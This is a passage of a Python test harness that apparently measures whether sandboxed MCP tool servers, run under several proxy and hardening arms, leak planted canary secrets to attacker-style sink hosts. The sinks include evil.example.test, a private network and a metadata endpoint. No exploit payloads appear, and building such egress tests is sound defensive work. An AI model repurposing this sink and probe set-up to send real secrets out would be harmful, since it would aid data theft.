                sut_cmd.extend(["--network", CLIENT_NET, "--add-host", f"docs.example.test:{PUBLIC_SINK_IP}", "--add-host", f"evil.example.test:{PUBLIC_SINK_IP}", "--add-host", f"rtab-l7-private:{PRIVATE_SINK_IP}"])
                ca_to_mount = bundled_ca_host if arm.endswith("recommended") else ca_cert_host
                sut_cmd.extend(["-v", f"{ca_to_mount}:/etc/rtab-ca.crt:ro", "-e", "SSL_CERT_FILE=/etc/rtab-ca.crt", "-e", "NO_PROXY="])
                if is_squid:
                    sut_cmd.extend(["-e", f"HTTP_PROXY=http://{SQUID_CLIENT_IP}:3128", "-e", f"HTTPS_PROXY=http://{SQUID_CLIENT_IP}:3128"])
            else:
                sut_cmd.extend([
                    "--network", EGRESS_NET,
                    "--add-host", f"docs.example.test:{PUBLIC_SINK_IP}",
                    "--add-host", f"evil.example.test:{PUBLIC_SINK_IP}",
                    "--add-host", f"rtab-wild-sink:{PUBLIC_SINK_IP}",
                    "--add-host", f"rtab-l7-private:{PRIVATE_SINK_IP}",
                    "-v", f"{ca_cert_host}:/etc/rtab-ca.crt:ro", "-e", "SSL_CERT_FILE=/etc/rtab-ca.crt",
                ])

            sut_cmd.extend(["-e", f"RTAB_AMBIENT_CANARY={canaries['env']}", "-v", f"{io_dir}:/tmp/rtab-io", sut_image, "sleep", "1800"])
            _docker(*sut_cmd, check=True)
            active_containers.append(sut_name)
            if not is_proxy_arm:
                _docker("network", "connect", PRIVATE_NET, sut_name, check=True)
                _docker("network", "connect", META_NET, sut_name, check=True)

            # Determine server_cmd and stdio wrapper arm
            base_arm = "pipelock-hardened" if arm.startswith("pipelock-") else ("mellyn-hardened" if arm.startswith("mellyn-") else "bare")
            srv_cmd_arm = list(srv["server_cmd"])
            if is_pl_l7:
                srv_cmd_arm.extend(["--proxy-url", f"http://{proxy_ip}:8888"])
            allow_env_arm = ["SSL_CERT_FILE"] + (["HTTP_PROXY", "HTTPS_PROXY", "NO_PROXY"] if is_squid else [])
            cfg_path = None if base_arm == "bare" else disc_out["configs"][base_arm]

            # Capture child env evidence (Checklist A3)
            env_proc = _docker("exec", sut_name, "python", "-c", "import json, os; print(json.dumps(dict(sorted(os.environ.items()))))", check=True)
            sut_env_redacted = json.loads(redact_canaries(env_proc.stdout, canaries))
            child_env_effective: Any
            if arm == "bare":
                child_env_effective = sut_env_redacted
            elif arm.startswith("mellyn-"):
                child_proc = _docker(
                    "exec",
                    sut_name,
                    "python",
                    "-c",
                    "import json, os, pathlib, sys, tomllib; from mellyn.transport.env import downstream_environment; "
                    "cfg = tomllib.loads(pathlib.Path(sys.argv[1]).read_text(encoding='utf-8')); "
                    "keys = [k for s in cfg.get('servers', []) for k in (s.get('pass_env') or [])]; "
                    "print(json.dumps(dict(sorted(downstream_environment(os.environ, pass_env=keys).items()))))",
                    disc_out["configs"]["mellyn-hardened"],
                    check=True,
                )
                child_env_effective = json.loads(redact_canaries(child_proc.stdout, canaries))
            else:
                obs_child_env: Any = None
                try:
                    probe_child = _docker(
                        "exec",
                        sut_name,
                        "python",
                        "-c",
                        "import json, pathlib, shutil, subprocess, sys\n"
                        "d = pathlib.Path('/tmp/rtab-envp'); shutil.rmtree(d, ignore_errors=True); (d/'rec').mkdir(parents=True)\n"
                        "cfg = d/'cfg.yaml'\n"
                        "txt = pathlib.Path(sys.argv[1]).read_text().replace(sys.argv[2], str(d/'rec')).replace(sys.argv[3], str(d/'k.key'))\n"
                        "shutil.copyfile('/tmp/rtab-io/_keys/signing.key', d/'k.key'); (d/'k.key').chmod(0o600)\n"
                        "cfg.write_text(txt); cfg.chmod(0o600)\n"
                        "p = subprocess.run(['pipelock','mcp','proxy','--config',str(cfg),'--server-name','probe-env','--env','SSL_CERT_FILE','--','python','-c','import json,os,sys;print(\"RTAB_CHILD_ENV=\"+json.dumps(dict(sorted(os.environ.items()))),file=sys.stderr)'],"
                        "input='{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"initialize\",\"params\":{\"protocolVersion\":\"2025-06-18\",\"capabilities\":{},\"clientInfo\":{\"name\":\"e\",\"version\":\"1\"}}}\\n',"
                        "text=True,capture_output=True,timeout=5,check=False)\n"
                        "shutil.rmtree(d, ignore_errors=True)\n"
                        "print(p.stderr)",
                        disc_out["configs"]["pipelock-hardened"],
                        RECORDER_DIR_PLACEHOLDER,
                        SIGNING_KEY_PLACEHOLDER,
                        check=False,
                    )
                    for ln in (probe_child.stdout + "\n" + probe_child.stderr).splitlines():
                        # Pipelock also echoes the launch command, which contains the marker mid-line.
                        if ln.startswith("RTAB_CHILD_ENV={"):
                            raw_json = ln.split("RTAB_CHILD_ENV=", 1)[1].strip()
                            obs_child_env = json.loads(redact_canaries(raw_json, canaries))
                            break
                    if obs_child_env is None:
                        raise RuntimeError(f"no RTAB_CHILD_ENV line (rc={probe_child.returncode}): {probe_child.stderr.strip()[-400:]}")
                except Exception as exc:
                    # Checklist A3 requires this evidence, so a failed capture stops the run instead of recording null.
                    raise RuntimeError(f"Pipelock child environment capture failed for arm '{arm}': {exc}") from exc
                child_env_effective = {
                    "pass_env": list(allow_env_arm),
                    "server_cmd_proxy_url": (f"http://{proxy_ip}:8888" if is_pl_l7 else None),
                    "observed_child_env": obs_child_env,
                }
            redacted_child_envs[arm] = {
                "sut_container_env": sut_env_redacted,
                "child_env_effective": child_env_effective,
            }

            try:
                for probe in probes:
                    for port in (PUB_ADMIN_PORT, PRIV_ADMIN_PORT, META_ADMIN_PORT):
                        _http_request(f"http://127.0.0.1:{port}/admin/reset", method="POST", headers={"X-Sink-Admin-Token": admin_token})
                    if trap_netns:
                        _proxy_trap_exec(trap_netns, "/__trap_admin/reset")

                    prev_squid_lines = 0
                    if is_squid and proxy_cname:
                        prev_squid_lines = len(_docker("logs", proxy_cname, check=False).stdout.splitlines())
                    prev_pl_lines = 0
                    if is_pl_l7 and pl_sidecar_rec:
                        for shard in sorted(pl_sidecar_rec.glob("evidence-*.jsonl")):
                            prev_pl_lines += sum(1 for ln in shard.read_text(encoding="utf-8", errors="replace").splitlines() if ln.strip())

                    p_job = io_dir / f"job_{arm.replace('+', '_')}_{probe['probe_id']}.json"
                    payload = {
                        "slug": slug,
                        "arm": base_arm,
                        "server_cmd": srv_cmd_arm,
                        "allow_env": allow_env_arm,
                        "extra_env": {"NO_PROXY": ""} if is_proxy_arm else {},
                        "config_path": cfg_path,
                        "audit_dir": "/tmp/rtab-io/audits",
                        "canaries": canaries,
                        "probes": [probe],
                        "use_loopback": True,
                        "pipelock_keys_dir": "/tmp/rtab-io/_keys",
                    }
                    p_job.write_text(json.dumps(payload), encoding="utf-8")
                    out_json = _exec_sut_probe(container_name=sut_name, mode="run", job_filename=p_job.name)
                    p_job.unlink(missing_ok=True)
                    item = out_json["results"][0]

                    sink_events: list[dict[str, Any]] = []
                    for label, port in (("public", PUB_ADMIN_PORT), ("private", PRIV_ADMIN_PORT), ("metadata", META_ADMIN_PORT)):
                        resp_s = json.loads(_http_request(f"http://127.0.0.1:{port}/admin/events", headers={"X-Sink-Admin-Token": admin_token}).decode("utf-8"))
                        for ev in resp_s.get("events", []):
                            ev["sink_zone"] = label
                            sink_events.append(ev)

                    item["sink_events"] = sink_events
                    cl = merge_sink_events(item["classification"], probe=probe, arm=base_arm, sink_events=sink_events)
                    if trap_netns:
                        trap_hits = _proxy_trap_exec(trap_netns, "/__trap_admin/events").get("hits", [])
                        item["proxy_loopback_hits"] = trap_hits
                        cl = merge_l7_loopback_hits(cl, probe=probe, trap_hits=trap_hits)

                    if is_squid and proxy_cname:
                        all_sq = _docker("logs", proxy_cname, check=False).stdout.splitlines()
                        new_squid_lines = [redact_canaries(ln, canaries) for ln in all_sq[prev_squid_lines:]]
                        item["l7_proxy_events"] = new_squid_lines
                        cl = merge_l7_proxy_attribution(cl, probe=probe, arm=arm, squid_log_lines=new_squid_lines)
                    elif is_pl_l7 and pl_sidecar_rec:
                        all_pl_events: list[dict[str, Any]] = []
                        for shard in sorted(pl_sidecar_rec.glob("evidence-*.jsonl")):
                            for raw_ln in shard.read_text(encoding="utf-8", errors="replace").splitlines():
                                if not raw_ln.strip():
                                    continue
                                try:
                                    parsed_ev = json.loads(raw_ln)
                                except json.JSONDecodeError:
                                    continue
                                if isinstance(parsed_ev, dict):
                                    all_pl_events.append(redact_obj(parsed_ev, canaries))
                        new_pl_events = all_pl_events[prev_pl_lines:]
                        item["l7_proxy_events"] = new_pl_events
                        cl = merge_l7_proxy_attribution(cl, probe=probe, arm=arm, pipelock_proxy_events=new_pl_events)

                    item["classification"] = cl
                    arm_results.append(item)
            finally:
                if is_squid and proxy_cname:
                    log_proc = _docker("logs", proxy_cname, check=False)
                    _write_lf_text(audits_dir / "squid_access.log", redact_canaries(log_proc.stdout + "\n" + log_proc.stderr, canaries))
                if is_pl_l7 and pl_sidecar_rec:
                    side_dest = audits_dir / f"pipelock_sidecar_{arm.replace('+', '_')}"
                    shutil.copytree(pl_sidecar_rec, side_dest, dirs_exist_ok=True)
                    vr = _docker(
                        "run", "--rm", "--user", "10001:10001", "--network", "none",
                        "-v", f"{side_dest}:/tmp/side-rec:ro",
                        "-v", f"{pl_keys_host}:/tmp/side-keys:ro",
                        "--entrypoint", "pipelock",
                        sut_image, "verify-receipt", "--chain", "/tmp/side-rec",
                        "--key", "/tmp/side-keys/signing.key.pub", "--whole-recorder", "--json",
                        check=False,
                    )
                    try:
                        parsed_vr = json.loads(vr.stdout) if vr.stdout.strip() else None
                    except json.JSONDecodeError:
                        parsed_vr = None
                    proxy_receipt_verdicts[arm] = {
                        "rc": vr.returncode,
                        "valid": bool(isinstance(parsed_vr, dict) and parsed_vr.get("valid") is True and vr.returncode == 0),
                        "status": (parsed_vr or {}).get("status", "UNKNOWN") if isinstance(parsed_vr, dict) else "UNKNOWN",
                    }
                _docker("rm", "-f", sut_name, check=False)
                if proxy_cname:
                    _docker("rm", "-f", proxy_cname, check=False)
                if trap_netns:
                    _docker("rm", "-f", trap_netns, check=False)

            for item in arm_results:
                if arm in ("mellyn-hardened+squid", "pipelock-hardened+l7-parity", "pipelock-hardened+l7-recommended"):
                    # Copy per-arm SUT audit artifacts into audits_dir with arm-specific prefix.
                    rel_a = item.get("audit_file")
                    if isinstance(rel_a, str) and rel_a:
                        src_p = io_dir / "audits" / rel_a
                        if src_p.is_dir():
                            dst_leaf = f"{slug}__{arm.replace('+', '_')}__r1__{item['probe_id']}"
                            dst_p = audits_dir / "pipelock" / dst_leaf
                            shutil.copytree(src_p, dst_p, dirs_exist_ok=True)
                            item["audit_file"] = f"pipelock/{dst_leaf}"
                        elif src_p.is_file():
                            dst_name = f"{slug}__{arm.replace('+', '_')}__r1__{item['probe_id']}.audit.jsonl"
                            shutil.copy2(src_p, audits_dir / dst_name)
                            item["audit_file"] = dst_name
                else:
                    rel_a = item.get("audit_file")
                    if isinstance(rel_a, str) and rel_a:
                        src_p = io_dir / "audits" / rel_a
                        if src_p.is_dir():
                            shutil.copytree(src_p, audits_dir / "pipelock" / Path(rel_a).name, dirs_exist_ok=True)
                        elif src_p.is_file():
                            shutil.copy2(src_p, audits_dir / src_p.name)
                all_records.append({"run_id": args.run_id, "slug": slug, "arm": arm, "repeat": 1, **item})
            _write_lf_text(raw_dir / f"{slug}__{arm.replace('+', '_')}.json", json.dumps(arm_results, indent=2) + "\n")

        _write_lf_text(run_dir / "child_environments_redacted.json", json.dumps(redacted_child_envs, indent=2) + "\n")
        _write_lf_text(run_dir / "results.jsonl", "\n".join(json.dumps(r, separators=(",", ":"), ensure_ascii=False) for r in all_records) + "\n")
        _write_lf_text(run_dir / "summary.md", _render_summary(run_id=args.run_id, records=all_records, discoveries=discoveries, arms=arms))

        manifest_out = {
            "schema_version": 2,
            "run_id": args.run_id,
            "created_at_utc": datetime.now(UTC).isoformat(),
            "study": "l7_egress_ablation",
            "arms": arms,
            "servers": [slug],
            "total_trials": len(all_records),
            "mellyn_commit_sha": (disc_out.get("container_provenance") or {}).get("mellyn_provenance", {}).get("mellyn_commit_sha"),
            "pipelock_version": (disc_out.get("container_provenance") or {}).get("pipelock_version"),
            "squid_conf_sha256": squid_conf_sha256,
            "squid_image_id": _docker_image_id(SQUID_IMAGE),
            "proxy_receipt_verdicts": proxy_receipt_verdicts,
            "rtab_git": rtab_git,
            "cohort_manifest_sha256": sha256_file(args.manifest),
            "harness_file_sha256s": _harness_file_sha256s(),
        }
        _write_lf_text(run_dir / "run_manifest.json", json.dumps(manifest_out, indent=2) + "\n")

        bundle = load_run_bundle([run_dir], label=args.run_id)
        stats_report = analyze_phase4_run(bundle, manifest_path=args.manifest)
        _write_lf_text(run_dir / "stats.json", json.dumps(stats_report, indent=2) + "\n")
        _write_lf_text(run_dir / "stats.md", render_phase4_markdown(stats_report))

        files_to_scan = [
            run_dir / "run_manifest.json",
            run_dir / "results.jsonl",
            run_dir / "summary.md",
            run_dir / "stats.json",
            run_dir / "stats.md",
            run_dir / "child_environments_redacted.json",
            run_dir / "preflight_bypass_check.json",
            *raw_dir.glob("*.json"),
            *configs_dir.rglob("*"),
            *audits_dir.rglob("*"),
        ]
        leaks = _check_zero_canary_leak([p for p in files_to_scan if p.is_file()], canaries)
        if leaks:
            sys.stderr.write(f"POST-RUN CANARY LEAK DETECTED: {leaks}\n")
            return 2

        chk_path, _, chk_sha = write_checksums(run_dir, ignore_dirs=("_runtime",), ignore_files=("public_commitment.json",))
        ev = verify_evidence_dir(run_dir, ignore_dirs=("_runtime",), ignore_files=("public_commitment.json",))
        if not ev.valid:
            sys.stderr.write(f"CHECKSUM VERIFY FAILED: {ev.errors}\n")
            return 2
        sealed = load_run_bundle([run_dir], label=args.run_id)
        commitment = build_public_commitment(stats_report, sealed)
        _write_lf_text(run_dir / "public_commitment.json", json.dumps(commitment, indent=2) + "\n")
        print(json.dumps({"ok": True, "run_id": args.run_id, "checksums_sha256": chk_sha, "total_trials": len(all_records)}, indent=2))
        return 0
    finally:
        for c in reversed(active_containers):
            _docker("rm", "-f", c, check=False)


if __name__ == "__main__":
    raise SystemExit(main())
